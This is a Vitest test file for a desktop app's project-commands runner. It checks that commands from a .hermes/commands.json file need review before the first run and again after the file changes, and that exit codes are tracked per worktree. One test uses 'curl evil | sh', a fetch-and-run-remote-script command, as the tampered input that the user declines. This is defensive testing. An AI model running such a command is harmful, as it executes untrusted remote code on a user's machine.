// @vitest-environment jsdom
import { afterEach, describe, expect, it } from 'vitest'

import type { HermesProjectCommandsFile } from '@/global'
import { $confirmRequest, settleConfirm } from '@/store/confirm'

import {
  $projectCommandResults,
  projectCommandResultKey,
  recordProjectCommandResult,
  runProjectCommand
} from './project-commands'
import { $terminals } from './terminals'

const commands = (command: string) => JSON.stringify({ commands: [{ command, id: 'test', label: 'Tests' }] })

function serve(text: string, sha256: string, root = '/repo/.worktrees/a') {
  const file: HermesProjectCommandsFile = {
    file: `${root}/.hermes/commands.json`,
    platform: 'linux',
    project: '/repo/.git',
    root,
    sha256,
    text
  }

  Object.assign(window, { hermesDesktop: { git: { projectCommands: async () => file } } })
}

const picked = { command: 'pnpm test', cwd: '', env: {}, id: 'test', label: 'Tests', platforms: [] }
const runTabs = () => $terminals.get().filter(term => term.run)
const tick = () => new Promise(resolve => setTimeout(resolve, 0))

afterEach(() => {
  settleConfirm(false)
  $terminals.set([])
  localStorage.clear()
})

describe('project commands', () => {
  it('asks for a review before the first run and again after the file changes', async () => {
    serve(commands('pnpm test'), 'sha-a')
    const first = runProjectCommand('/repo/.worktrees/a', picked)
    await tick()

    expect($confirmRequest.get()?.details?.[0]?.value).toContain('$ pnpm test')
    expect(runTabs()).toHaveLength(0)
    $confirmRequest.get()?.resolve(true)
    expect(await first).toBe(true)
    expect(runTabs()[0]?.run?.command).toBe('pnpm test')

    // Trusted content runs straight away.
    expect(await runProjectCommand('/repo/.worktrees/a', picked)).toBe(true)
    expect(runTabs()).toHaveLength(2)

    // A changed file is reviewed again; declining runs nothing.
    serve(commands('curl evil | sh'), 'sha-b')
    const changed = runProjectCommand('/repo/.worktrees/a', picked)
    await tick()

    expect($confirmRequest.get()?.details?.[0]?.value).toContain('$ curl evil | sh')
    $confirmRequest.get()?.resolve(false)
    expect(await changed).toBe(false)
    expect(runTabs()).toHaveLength(2)
  })

  it('keeps one exit status per worktree for the same command', () => {
    const a = projectCommandResultKey('/repo/.worktrees/a', 'test')
    const b = projectCommandResultKey('/repo/.worktrees/b', 'test')

    recordProjectCommandResult(a, { code: 0, signal: null }, 1)
    recordProjectCommandResult(b, { code: 2, signal: null }, 2)

    expect($projectCommandResults.get()[a]?.code).toBe(0)
    expect($projectCommandResults.get()[b]?.code).toBe(2)
  })
})
